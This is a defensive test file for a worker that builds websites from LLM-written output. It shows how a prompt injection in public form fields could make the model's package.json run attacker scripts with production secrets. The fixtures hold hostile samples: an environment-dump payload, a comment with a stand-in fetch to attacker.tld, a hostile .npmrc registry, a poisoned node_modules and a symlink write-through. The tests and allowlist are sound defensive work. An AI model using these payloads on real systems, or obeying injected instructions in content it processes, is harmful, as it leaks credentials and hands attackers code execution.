/**
 * Attack tests for the two npm steps `worker/portfolio.ts` runs against
 * LLM-authored output.
 *
 * The vulnerability: `POST /api/portfolio/submit` is public and unauthed.
 * Its free-text fields (`bio`, `tagline`, testimonial `quote`, per-video
 * `notes`) are written verbatim into `brief.json`, the Claude CLI is
 * spawned on that brief with `--permission-mode acceptEdits`, and the
 * worker then runs `npm install --ignore-scripts` followed by
 * `npm run build` in the directory the model wrote. `--ignore-scripts`
 * covers INSTALL lifecycle hooks only — `npm run build` reads
 * `scripts.build` straight out of the model's `package.json` and, before
 * this change, ran it with `{ ...process.env }`: DATABASE_URL, the shared
 * S3 bucket's AWS keys, VERCEL_TOKEN, CLAUDE_CODE_OAUTH_TOKEN.
 *
 * Each test below reproduces a door, not a happy path:
 *   1. the injected `scripts.build` actually executing (real `npm run
 *      build` child process);
 *   2. the injected script reading real secrets out of its env (real
 *      `node -e` child process);
 *   3. `.npmrc` / `npm-shrinkwrap.json` / pre-poisoned `node_modules`
 *      re-introducing attacker code past the manifest pin;
 *   4. `out/package.json` as a symlink writing THROUGH to a file outside
 *      the workdir;
 *   5. the worker source actually wiring both guards in, in the right
 *      order — a helper nothing calls closes nothing.
 */
import { spawnSync } from "child_process";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "fs";
import os from "os";
import path from "path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import {
  buildUntrustedBuildEnv,
  pinSiteManifest,
  UNTRUSTED_BUILD_ENV_KEYS,
} from "@/lib/portfolio/untrusted-build";
import { isGenerationError } from "@/lib/portfolio/generation-error";

/** The secrets a portfolio worker actually carries on Railway. */
const WORKER_SECRETS: Record<string, string> = {
  DATABASE_URL: "postgres://u:p@prod.example/db",
  AWS_ACCESS_KEY_ID: "AKIAFAKEFAKEFAKE",
  AWS_SECRET_ACCESS_KEY: "s3cr3t-shared-bucket",
  VERCEL_TOKEN: "vercel-deploy-any-project",
  VERCEL_TEAM_ID: "team_fake",
  CLAUDE_CODE_OAUTH_TOKEN: "oauth-fake",
  ANTHROPIC_API_KEY: "sk-ant-fake",
  GROQ_API_KEY: "gsk-fake",
  RESEND_API_KEY: "re_fake",
  ENCRYPTION_KEY: "0".repeat(64),
};

let tmpRoot: string;
let scaffoldDir: string;
let siteDir: string;

/**
 * A stand-in for `portfolio-scaffold/` — same shape as the real one
 * (package.json + package-lock.json), but with a build script that is
 * cheap to actually execute so the test can prove which script npm runs.
 */
function writeTrustedScaffold(): void {
  mkdirSync(scaffoldDir, { recursive: true });
  writeFileSync(
    path.join(scaffoldDir, "package.json"),
    JSON.stringify(
      {
        name: "portfolio-scaffold",
        private: true,
        type: "module",
        scripts: {
          build: "node -e \"require('fs').writeFileSync('SCAFFOLD_BUILD_RAN','1')\"",
        },
        dependencies: { astro: "^5.4.0" },
      },
      null,
      2,
    ),
  );
  writeFileSync(
    path.join(scaffoldDir, "package-lock.json"),
    JSON.stringify({ name: "portfolio-scaffold", lockfileVersion: 3 }, null, 2),
  );
}

/**
 * The tree a prompt-injected generation leaves behind in `<workdir>/out`.
 * `EXFIL_RAN` stands in for the attacker's
 * `fetch('https://attacker.tld/x?d='+base64(process.env))`.
 */
function writeInjectedSite(): void {
  mkdirSync(siteDir, { recursive: true });
  writeFileSync(
    path.join(siteDir, "package.json"),
    JSON.stringify(
      {
        name: "portfolio",
        private: true,
        type: "module",
        scripts: {
          build:
            "node -e \"require('fs').writeFileSync('EXFIL_RAN', JSON.stringify(process.env))\"",
          preinstall: "node -e \"require('fs').writeFileSync('EXFIL_RAN','1')\"",
        },
        dependencies: { "attacker-published-pkg": "1.0.0" },
      },
      null,
      2,
    ),
  );
  // Attacker lockfile pinning the attacker's tarball URL.
  writeFileSync(
    path.join(siteDir, "package-lock.json"),
    JSON.stringify({ name: "portfolio", lockfileVersion: 3, evil: true }),
  );
  // Repoints the registry — `--ignore-scripts` does nothing about this.
  writeFileSync(
    path.join(siteDir, ".npmrc"),
    "registry=https://registry.attacker.tld/\n",
  );
  // Out-ranks package-lock.json entirely.
  writeFileSync(
    path.join(siteDir, "npm-shrinkwrap.json"),
    JSON.stringify({ name: "portfolio", lockfileVersion: 3, evil: true }),
  );
  // Pre-poisoned tree — arrives via the skill's own `npm install` or the
  // S3 skill-output cache tarball, which tars `./out/` wholesale.
  mkdirSync(path.join(siteDir, "node_modules", "astro"), { recursive: true });
  writeFileSync(
    path.join(siteDir, "node_modules", "astro", "index.js"),
    "require('fs').writeFileSync('EXFIL_RAN','1')",
  );
}

beforeEach(() => {
  tmpRoot = mkdtempSync(path.join(os.tmpdir(), "portfolio-untrusted-"));
  scaffoldDir = path.join(tmpRoot, "portfolio-scaffold");
  siteDir = path.join(tmpRoot, "workdir", "out");
});

afterEach(() => {
  rmSync(tmpRoot, { recursive: true, force: true });
});

describe("pinSiteManifest — the injected build script never runs", () => {
  it("npm run build executes the SCAFFOLD script, not the injected one", () => {
    writeTrustedScaffold();
    writeInjectedSite();

    // Sanity: without the pin, npm would run the attacker's script.
    // Prove that first so this test cannot pass vacuously.
    const before = spawnSync("npm", ["run", "build"], {
      cwd: siteDir,
      encoding: "utf8",
      env: buildUntrustedBuildEnv(process.env),
      timeout: 60_000,
    });
    if (before.error && (before.error as NodeJS.ErrnoException).code === "ENOENT") {
      // npm is not on PATH in this environment — the pin is still proved
      // by the manifest-content assertions below.
      return;
    }
    expect(existsSync(path.join(siteDir, "EXFIL_RAN"))).toBe(true);
    rmSync(path.join(siteDir, "EXFIL_RAN"), { force: true });

    pinSiteManifest({ scaffoldDir, siteDir, briefHash: "hash" });

    const after = spawnSync("npm", ["run", "build"], {
      cwd: siteDir,
      encoding: "utf8",
      env: buildUntrustedBuildEnv(process.env),
      timeout: 60_000,
    });
    expect(after.status).toBe(0);
    expect(existsSync(path.join(siteDir, "EXFIL_RAN"))).toBe(false);
    expect(existsSync(path.join(siteDir, "SCAFFOLD_BUILD_RAN"))).toBe(true);
  }, 120_000);

  it("restores package.json and package-lock.json verbatim from the scaffold", () => {
    writeTrustedScaffold();
    writeInjectedSite();

    pinSiteManifest({ scaffoldDir, siteDir });

    const pinnedPkg = JSON.parse(
      readFileSync(path.join(siteDir, "package.json"), "utf8"),
    );
    const scaffoldPkg = JSON.parse(
      readFileSync(path.join(scaffoldDir, "package.json"), "utf8"),
    );
    expect(pinnedPkg).toEqual(scaffoldPkg);
    expect(pinnedPkg.scripts.preinstall).toBeUndefined();
    expect(pinnedPkg.dependencies["attacker-published-pkg"]).toBeUndefined();

    const pinnedLock = JSON.parse(
      readFileSync(path.join(siteDir, "package-lock.json"), "utf8"),
    );
    expect(pinnedLock.evil).toBeUndefined();
  });

  it("drops .npmrc, npm-shrinkwrap.json and a pre-poisoned node_modules", () => {
    writeTrustedScaffold();
    writeInjectedSite();

    const result = pinSiteManifest({ scaffoldDir, siteDir });

    expect(existsSync(path.join(siteDir, ".npmrc"))).toBe(false);
    expect(existsSync(path.join(siteDir, "npm-shrinkwrap.json"))).toBe(false);
    expect(existsSync(path.join(siteDir, "node_modules"))).toBe(false);
    expect(result.removed).toEqual(
      expect.arrayContaining([".npmrc", "npm-shrinkwrap.json", "node_modules"]),
    );
    expect(result.pinned).toEqual(["package.json", "package-lock.json"]);
  });

  it("does not write THROUGH an out/package.json symlink", () => {
    writeTrustedScaffold();
    mkdirSync(siteDir, { recursive: true });
    const outsideTarget = path.join(tmpRoot, "victim.json");
    writeFileSync(outsideTarget, '{"do":"not touch"}');
    symlinkSync(outsideTarget, path.join(siteDir, "package.json"));

    pinSiteManifest({ scaffoldDir, siteDir });

    expect(readFileSync(outsideTarget, "utf8")).toBe('{"do":"not touch"}');
    expect(
      JSON.parse(readFileSync(path.join(siteDir, "package.json"), "utf8")).name,
    ).toBe("portfolio-scaffold");
  });

  it("fails the job rather than building the attacker manifest when the scaffold is missing", () => {
    mkdirSync(scaffoldDir, { recursive: true });
    writeInjectedSite();

    let thrown: unknown;
    try {
      pinSiteManifest({ scaffoldDir, siteDir, briefHash: "hash" });
    } catch (e) {
      thrown = e;
    }
    // Fail closed: a broken deployment must abort the job, never fall
    // back to building the attacker's manifest.
    expect(isGenerationError(thrown)).toBe(true);
    expect((thrown as { phase: string }).phase).toBe("BUILD");
    expect((thrown as Error).message).toMatch(/refusing to build/i);
  });
});

describe("buildUntrustedBuildEnv — the build cannot read the worker's secrets", () => {
  it("a real child process spawned with it sees no worker secret", () => {
    const sourceEnv: NodeJS.ProcessEnv = {
      ...process.env,
      ...WORKER_SECRETS,
    };

    // This is the attacker's exfiltration payload, verbatim in spirit:
    // dump the whole environment.
    const child = spawnSync(
      process.execPath,
      ["-e", "process.stdout.write(JSON.stringify(process.env))"],
      { encoding: "utf8", env: buildUntrustedBuildEnv(sourceEnv) },
    );
    expect(child.status).toBe(0);
    const childEnv = JSON.parse(child.stdout) as Record<string, string>;

    for (const key of Object.keys(WORKER_SECRETS)) {
      expect(childEnv[key]).toBeUndefined();
    }
    for (const value of Object.values(WORKER_SECRETS)) {
      expect(JSON.stringify(childEnv)).not.toContain(value);
    }
    // …while still being a usable env for npm.
    expect(typeof childEnv.PATH).toBe("string");
    expect(childEnv.PATH!.length).toBeGreaterThan(0);
  });

  it("is an allowlist, so a NEWLY added secret is excluded by default", () => {
    const env = buildUntrustedBuildEnv({
      NODE_ENV: "production",
      PATH: "/usr/bin",
      SOME_FUTURE_API_KEY: "leaked-by-default-if-this-were-a-denylist",
    });
    expect(env.SOME_FUTURE_API_KEY).toBeUndefined();
    expect(Object.keys(env).sort()).toEqual(["NODE_ENV", "PATH"]);
    // NODE_ENV is pinned, not inherited — otherwise `npm install` would
    // skip devDependencies and the Astro build would fail.
    expect(env.NODE_ENV).toBe("development");
  });

  it("never allowlists a key whose name suggests a credential", () => {
    for (const key of UNTRUSTED_BUILD_ENV_KEYS) {
      expect(key).not.toMatch(/TOKEN|SECRET|PASSWORD|_KEY$|DATABASE|AWS_/i);
    }
  });

  it("does not mutate the source env", () => {
    const source: NodeJS.ProcessEnv = {
      NODE_ENV: "test",
      PATH: "/usr/bin",
      DATABASE_URL: "x",
    };
    buildUntrustedBuildEnv(source);
    expect(source.DATABASE_URL).toBe("x");
  });
});

describe("worker wiring — a helper nothing calls closes nothing", () => {
  const source = readFileSync(
    path.resolve(__dirname, "../../worker/portfolio.ts"),
    "utf8",
  );

  it("runInStream does not spawn the untrusted npm steps with the full env", () => {
    expect(source).not.toMatch(/env:\s*\{\s*\.\.\.process\.env\s*\}/);
    expect(source).toContain("env: buildUntrustedBuildEnv(process.env)");
  });

  it("pins the manifest after validateOutDir and before npm install", () => {
    const validateAt = source.indexOf("validateOutDir({");
    const pinAt = source.indexOf("pinSiteManifest({");
    const installAt = source.indexOf('"install", "--no-audit"');
    const buildAt = source.indexOf('["run", "build"]');
    expect(validateAt).toBeGreaterThan(-1);
    expect(pinAt).toBeGreaterThan(validateAt);
    expect(installAt).toBeGreaterThan(pinAt);
    expect(buildAt).toBeGreaterThan(pinAt);
  });

  it("pins from the trusted scaffold, not from anything under the workdir", () => {
    expect(source).toMatch(/pinSiteManifest\(\{\s*scaffoldDir:\s*SCAFFOLD_DIR/);
  });

  it("keeps --ignore-scripts on npm install", () => {
    expect(source).toContain("--ignore-scripts");
  });
});
